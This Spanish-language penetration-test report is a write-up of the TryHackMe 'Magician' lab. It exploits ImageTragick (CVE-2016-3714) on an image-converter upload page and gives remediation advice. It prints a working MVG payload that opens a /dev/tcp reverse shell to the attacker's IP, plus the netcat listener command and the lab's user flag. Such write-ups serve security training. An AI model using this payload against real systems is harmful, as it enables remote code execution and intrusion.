# Informe de Test de Intrusión — Magician (TryHackMe)

Metodología: Enumeración de Infraestructura → Metodología Web

---

## 1.0 Informe de test de intrusión

### 1.1 Introducción

Este informe recoge todos los pasos necesarios para comprometer con éxito la máquina **Magician** de TryHackMe. Se incluye, junto a cada paso, la información de apoyo utilizada (capturas, comandos y pruebas). El documento está redactado desde el punto de vista de la **corrección y la reproducibilidad**: siguiendo estos pasos debe ser posible volver a comprometer la máquina.

### 1.2 Objetivo

El objetivo de esta evaluación es realizar un test de intrusión contra el sistema objetivo, obteniendo acceso siguiendo un enfoque metódico, desde el reconocimiento inicial hasta la obtención de la flag de usuario.

### 1.3 Requisitos

Se requiere completar el informe incluyendo las siguientes secciones:

- Resumen general de alto nivel y recomendaciones (no técnico).
- Descripción de la metodología y de los pasos realizados.
- Cada hallazgo acompañado de capturas, comandos, código de ejemplo y el fichero de prueba (`proof` / flags).

---

## 2.0 Informe — Resumen de alto nivel

Se encargó la realización de un test de intrusión contra la máquina **Magician (10.130.139.167)**. El objetivo era evaluar el sistema, identificar los servicios expuestos y explotar sus fallos, reportando los hallazgos.

- **Magician** — Se obtuvo una shell a través de la aplicación web de conversión de imágenes del puerto 8081, vulnerable a **ImageMagick / ImageTragick (CVE-2016-3714)**, consiguiendo la flag de usuario.

### 2.1 Informe — Recomendaciones

- Actualizar **ImageMagick** a una versión no afectada y endurecer `policy.xml` deshabilitando los *coders/delegates* peligrosos (`MVG`, `MSL`, `HTTPS`, etc.).
- Validar el contenido real de los ficheros subidos (no confiar en la extensión) y procesarlos de forma aislada.
- No exponer pistas de explotación en los banners de servicios (el banner del FTP revelaba el vector de ataque).

---

## 3.0 Informe — Metodologías

### 3.1 Informe — Recopilación de información

La dirección IP concreta del objetivo fue:

**Red del laboratorio**
```
10.130.139.167
```

IP de la máquina atacante (túnel VPN): `192.168.153.159`

### 3.2 Informe — Enumeración de servicios

| Dirección IP del servidor | Puertos abiertos | Servicio / Banner |
|---------------------------|------------------|-------------------|
| 10.130.139.167 | TCP: 21 | FTP |
| 10.130.139.167 | TCP: 8080 | http-proxy |
| 10.130.139.167 | TCP: 8081 | blackice-icecap (HTTP) |

### 3.3 Informe — Explotación (Penetration)

**Vulnerabilidad explotada:** ImageMagick — *ImageTragick* (CVE-2016-3714)
**Sistema vulnerable:** 10.130.139.167 (puerto 8081)
**Explicación de la vulnerabilidad:** ImageMagick procesa ficheros usando *delegates* definidos en `delegates.xml`, implementados mediante `system()`. Un filtrado insuficiente del parámetro `%M` permite **inyección de comandos** al procesar una imagen manipulada, derivando en ejecución remota de código.
**Corrección de la vulnerabilidad:** actualizar ImageMagick y aplicar una `policy.xml` restrictiva.
**Severidad:** Crítica

**Recopilación de información:**

Escaneo completo de puertos con Nmap:

```bash
nmap -T4 10.130.139.167 -p-
```

![](<imagenes/Pasted image 20261206103535.png>)

El servicio FTP permite *login anónimo*. El banner (*"THE MAGIC DOOR"*) da directamente una **pista**: hace referencia a `https://imagetragick.com`. El usuario anónimo no tiene permisos sobre ningún comando:

![](<imagenes/Pasted image 20261206103458.png>)

El puerto 8080 no ofrece nada aprovechable (*Whitelabel Error Page*):

![](<imagenes/Pasted image 20261206103739.png>)

El puerto 8081 aloja un conversor de imágenes **PNG → JPG** ("PNG to JPG converter - It works like magic!"):

![](<imagenes/Captura de pantalla 2026-12-06 103834 1.png>)

La pista del FTP (`imagetragick.com`) describe el CVE-2016-3714 y el abuso del parámetro `%M`:

![](<imagenes/Captura de pantalla 2026-12-06 104259.png>)

En **PayloadsAllTheThings** (sección *Image Tragik 1 & 2*) se encuentra el *payload* exacto de una *reverse shell* que se puede subir como si fuera un `.png`:

![](<imagenes/Captura de pantalla 2026-12-06 104547.png>)

Se crea el fichero `revshell.png` con el *payload*, ajustando la IP y el puerto del atacante (`192.168.153.159:7890`):

![](<imagenes/Captura de pantalla 2026-12-06 104838.png>)

Contenido del `revshell.png`:

```
push graphic-context
encoding "UTF-8"
viewbox 0 0 1 1
affine 1 0 0 1 0 0
push graphic-context
image Over 0,0 1,1 '|/bin/sh -i > /dev/tcp/192.168.153.159/7890 0<&1 2>&1'
pop graphic-context
pop graphic-context
```

Se envía la subida del fichero (mediante Burp Repeater, `POST /upload`) para que el servidor lo procese con ImageMagick:

![](<imagenes/Captura de pantalla 2026-12-06 105108.png>)

Con un *listener* a la escucha, al procesar la imagen se recibe la conexión y se obtiene shell como usuario **`magician`**:

```bash
nc -lnvp 7890
```

![](<imagenes/Captura de pantalla 2026-12-06 105140.png>)

En el *home* del usuario se encuentra la **flag de usuario** (`user.txt`):

![](<imagenes/Captura de pantalla 2026-12-06 105417.png>)

**Prueba (flag):**

```
user.txt → THM{simsalabim_hex_hex}
```

### 3.4 Informe — Limpieza (House Cleaning)

Tras completar los objetivos, se eliminaron de la máquina los artefactos introducidos durante la prueba: la *reverse shell* subida al conversor (`revshell.png` y las imágenes generadas en `uploads/`) y cualquier fichero temporal utilizado, dejando el sistema en su estado original.
